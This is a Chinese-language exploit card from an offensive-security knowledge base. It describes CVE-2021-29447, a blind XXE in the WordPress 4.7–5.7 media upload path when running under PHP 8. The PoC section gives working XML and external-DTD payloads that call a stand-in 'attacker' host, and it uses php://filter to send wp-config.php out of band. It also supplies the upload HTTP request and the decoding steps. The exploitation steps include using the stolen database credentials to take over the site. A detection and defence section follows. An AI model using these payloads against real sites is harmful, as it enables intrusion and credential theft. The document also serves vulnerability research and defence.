---
id: web-generic-xxe-wordpress-id3-ixml-media-upload-php8-oob
title: WordPress 4.7–5.7 + PHP 8 媒体库 ID3 iXML 盲 XXE：上传构造 RIFF 音频触发 LIBXML_NOENT，外部 DTD 外带 wp-config.php
type: scenario
domain: web
path: web/generic/xxe
technique: wordpress-getid3-ixml-media-upload-blind-xxe
tags:
- web
- xxe
- wordpress
- php8
- getid3
- media-upload
- blind-xxe
- oob-exfiltration
cve:
- CVE-2021-29447
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: WordPress 4.7–5.7（仅 PHP 8 环境），5.7.1 修复
verification:
  verified_by: verifier-V916
  verified_at: '2026-11-17T17:45:52+08:00'
  notes: 已对照原文与关键图片核对：受影响范围“WordPress 4.7–5.7 + 仅 PHP 8、5.7.1 及 4.7 起回溯修复”见原文 5.7.1 安全更新页图（image 01），affected_versions 成立；LIBXML_NOENT+getID3 XML2array、RIFF/WAVE/iXML 结构、avdataoffset=101、php://filter/zlib.deflate+base64、外部 DTD 两段实体外带、async-upload.php→wp_ajax_upload_attachment→media_handle_upload→wp_read_audio_metadata→getID3 调用链与图 02/04/22/24/40-46 一致。修正两处：①PHP8 是弃用(deprecated)而非移除 libxml_disable_entity_loader，5.7.1 修复正是恢复 @ 调用；②finfo 判定靠文件开头真实 MP3 ID3v2 头（101 字节），RIFF 位于其后的 avdataoffset=101，而非“构造 RIFF 头过 finfo”。与库内其他 XXE 卡非同一链。
url: /docs/web/generic/xxe/web-generic-xxe-wordpress-id3-ixml-media-upload-php8-oob/
draft: false
kb_aliases:
- WordPress XXE
- WordPress 5.7 XXE
- CVE-2021-29447
- getID3 iXML XXE
- 媒体库 XXE
- RIFF iXML XXE
- wp-config.php 外带
---

## 一句话结论

WordPress 4.7–5.7 在 PHP 8 下，媒体库处理音频元数据的 getID3 库把 RIFF/WAVE 的 `iXML` 块内容交给 `simplexml_load_string(..., LIBXML_NOENT)` 解析；由于 WP 为兼容 PHP 8 跳过了 `libxml_disable_entity_loader(true)`，而 `LIBXML_NOENT` 会重新启用实体替换，攻击者（具备上传权限的登录用户）上传一个按 RIFF 格式构造、携带外部实体声明的音频文件，即可触发盲 XXE，再通过外部 DTD 把 `wp-config.php` 等内容外带到自己的服务器。

## 原理

- **getID3 与 iXML**：WordPress 内置第三方库 getID3 用于提取音视频元数据。RIFF/WAVE 文件可以带一个 `iXML` 块，getID3 会把它当作 XML 交给 `getid3_lib::XML2array()`，后者用 `simplexml_load_string($XMLstring, 'SimpleXMLElement', LIBXML_NOENT)` 解析。`LIBXML_NOENT` 的本意是替换（substitute）实体，包括文档内部声明的实体引用。
- **PHP 版本差异与安全假设的松动**：PHP < 8 时 WP 在解析前调用 `libxml_disable_entity_loader(true)` 关闭外部实体加载，解析后再恢复；PHP 8.0 弃用（deprecated，函数仍存在但调用会产生告警）该函数，且 libxml ≥ 2.9 默认禁用外部实体加载，于是 WP 5.7 为兼容 PHP 8 在 `PHP_VERSION_ID >= 80000` 分支跳过调用它——但代码仍传入 `LIBXML_NOENT`；该标志要求替换实体，解析器会为替换去抓取外部实体，等于绕过默认防护。5.7.1 的修复正是恢复调用并以 `@` 抑制弃用告警：`$loader = @libxml_disable_entity_loader(true);`（案例 diff 与原文 0x5.3 均如此），外部实体被解析并读取 URI 的路径即被堵死。
- **从上传到解析的调用链**：登录用户通过 `wp-admin/async-upload.php` 的 `action=upload-attachment`（`wp_ajax_upload_attachment`，带 `_wpnonce`）上传文件 → `media_handle_upload` 调 `wp_handle_upload` 落盘 → 文件 MIME 以 `audio/` 开头时调用 `wp_read_audio_metadata`（`wp-admin/includes/media.php`）→ `getID3->analyze($file)` → `GetFileFormat` 按内容模式 `^(RIFF|SDSS|FORM)` 选中 `riff` 模块 → `getid3_riff->Analyze()` 解析到 `iXML` 块 → `XML2array` → `simplexml_load_string(..., LIBXML_NOENT)`。`finfo_file`/`wp_check_filetype_and_ext` 按文件头判定 MIME：案例在文件开头保留真实 MP3 的 ID3v2 头（标签共 101 字节，判为 `audio/mpeg`），getID3 解析时跳过该 ID3 标签、从 avdataoffset=101 开始读取 32KB，并在其中匹配 `^(RIFF|SDSS|FORM)`。
- **为什么需要 RIFF 结构**：getID3 只有在识别为 RIFF 类格式后才走 `getid3_riff` 模块；`iXML` 块内的数据长度由块头 4 字节决定，格式为 `RIFF|4 字节长度|WAVE|iXML|4 字节 XML 长度|XML 内容`，RIFF 签名需落在解析器从 avdataoffset 开始读取的头部范围内（案例 ID3v2 标签 101 字节，RIFF 紧随其后位于偏移 101）。
- **为什么是盲 XXE**：解析结果不回显到 HTTP 响应，只能通过外部 DTD 做带外（OOB）外带：第一个参数实体 `%sp` 从攻击者服务器加载 `xxe.dtd`，其中 `%data` 用 `php://filter/zlib.deflate/convert.base64-encode/resource=../wp-config.php` 读取目标文件（deflate 压缩再 base64，避免二进制和 `<?php` 破坏 XML/URL），`%param1` 再定义 `exfil` 实体把 `%data;` 拼进攻击者 HTTP URL，解析器发起请求即完成外带。
- **适用范围**：仅 PHP 8 环境；PHP 7.x 下 `libxml_disable_entity_loader(true)` 仍生效，无法触发。WordPress 5.7.1 及回溯版本修复。

## 触发条件

- WordPress 4.7–5.7 且运行在 PHP 8。
- 攻击者拥有可上传媒体的登录账号（默认作者角色即可上传；或通过其他方式获得上传能力/配合 CSRF）。
- 能提供一个外部 DTD 与接收外带请求的 HTTP 服务（内网可直接用目标可访问的地址，案例用 `docker.for.mac.localhost`）。
- 目标 `php://filter` 可用（默认开启），Web 进程对目标文件（如 `wp-config.php`）有读权限。
- 上传接口的 MIME 检测可被真实音频头满足（案例在文件开头放 MP3 的 ID3v2 头，`finfo_file` 判为 `audio/mpeg`）。

## 利用步骤

1. 准备恶意音频：文件开头放真实 MP3 的 ID3v2 头（案例 101 字节）使 `finfo_file` 判为 `audio/mpeg`；紧随其后按 `RIFF|任意 4 字节|WAVE|iXML|XML 长度|XML 内容` 组装（RIFF 即落在 avdataoffset=101），XML 中声明外部参数实体指向攻击者 DTD，以命中 getID3 的 riff 模块。
2. 在攻击者服务器放置 `xxe.dtd`（见 PoC），启动 HTTP 服务；另起端口监听带外请求。
3. 登录 WordPress，获取上传 nonce（媒体上传页/`wp-admin/async-upload.php` 表单），向 `wp-admin/async-upload.php` 以 `multipart/form-data` 提交 `action=upload-attachment`、`_wpnonce`、`name`、`async-upload` 文件字段。
4. 若文件被识别为 `audio/*`，`wp_read_audio_metadata` 触发 getID3 解析，`iXML` 中的外部 DTD 被加载，`wp-config.php` 经 deflate+base64 后进入外带 URL。
5. 从监听端口/canary 日志提取 URL 查询串，URL 解码后 base64 解码再用 zlib 解压，得到 `wp-config.php` 明文（数据库账号口令、认证密钥等）；可更换 resource 路径读取其他文件。
6. 用拿到的数据库凭据/密钥进一步接管站点或横向；也可对插件中同样调用 getID3 的功能重复利用。

## PoC

恶意音频的 XML 部分（置于 `iXML` 块）：

```xml
<!DOCTYPE r [
<!ELEMENT r ANY >
<!ENTITY % sp SYSTEM "http://attacker:8091/xxe.dtd">
%sp;
%param1;
]>
<r>&exfil;</r>
```

外部 DTD（`xxe.dtd`）：

```xml
<!ENTITY % data SYSTEM "php://filter/zlib.deflate/convert.base64-encode/resource=../wp-config.php">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://attacker:8092/?%data;'>">
```

文件结构（关键：前部放 RIFF 签名，iXML 块头写 XML 字节数）：

```text
RIFF | <4 字节长度> | WAVE | iXML | <4 字节 XML 长度> | <上面的 XML>
```

上传请求（要点）：

```http
POST /wp-admin/async-upload.php HTTP/1.1
Cookie: <登录会话>
Content-Type: multipart/form-data; boundary=...

--boundary
Content-Disposition: form-data; name="name"

test.mp3
--boundary
Content-Disposition: form-data; name="action"

upload-attachment
--boundary
Content-Disposition: form-data; name="_wpnonce"

<上传 nonce>
--boundary
Content-Disposition: form-data; name="async-upload"; filename="test.mp3"
Content-Type: audio/mpeg

<构造的 RIFF+XML 二进制>
--boundary--
```

案例中 WordPress 请求 `xxe.dtd` 后，监听端收到形如 `GET /?<base64> HTTP/1.1` 的请求，解码后得到 `wp-config.php` 内容。

## 变体与关联

- **同 sink 通用版**：任意 PHP 代码显式 `LIBXML_NOENT` 解析用户 XML 的 in-band 读文件/源码，见 [[web-generic-xxe-php-libxml-noent-inband-file-read]]；本卡是 WordPress 特定入口 + 盲 XXE 外带。
- **OOB 外带技巧**：外部 DTD + 参数实体拼 URL 见 [[web-generic-xxe-data-uri-upload-external-dtd-oob]]；`php://filter` 链见 [[web-generic-xxe-php-filter-ssrf-internal-lfi-chain]]。
- **容器型入口**：SVG/Office/SAML 上传触发 XXE 见 [[web-generic-xxe-svg-upload-inband-file-read]]、[[web-generic-xxe-ooxml-container-upload]]。
- **相关 WordPress 面**：媒体库/插件中调用 getID3 的其它功能（如视频元数据 `wp_read_video_metadata`）同样可达解析器；插件若直接使用 getID3 也可能复现。
- **边界**：PHP 7.x 不受影响；WP ≥ 5.7.1 修复；无上传权限或上传被严格禁用时失效；外带需要目标能访问攻击者的 DTD/接收地址，不出网时可考虑本地 DTD 或错误回显路径。

## 检测与防御

- **升级**：升级 WordPress 至 5.7.1+ 及后续版本（4.7 起各分支有回溯修复）。
- **代码/配置**：如自研代码使用 libxml，解析不可信 XML 时不要使用 `LIBXML_NOENT`，或改用 `libxml_set_external_entity_loader()` 返回 null 阻断外部实体；禁用不需要的上传类型。
- **检测**：上传音频/视频中出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM "php://filter`、`SYSTEM "http` 等特征；`RIFF`/`WAVE`/`iXML` 块内嵌 XML 的异常文件；Web 服务器向外部发出带超长 base64 查询串的 HTTP 请求；`wp-config.php` 等敏感文件被 Web 进程读取的审计事件。
- **响应**：发现外带请求后按时间窗排查上传记录与账号；轮换数据库凭据与 WP 认证密钥（AUTH_KEY/SECURE_AUTH_KEY 等），检查是否已被植入后门。
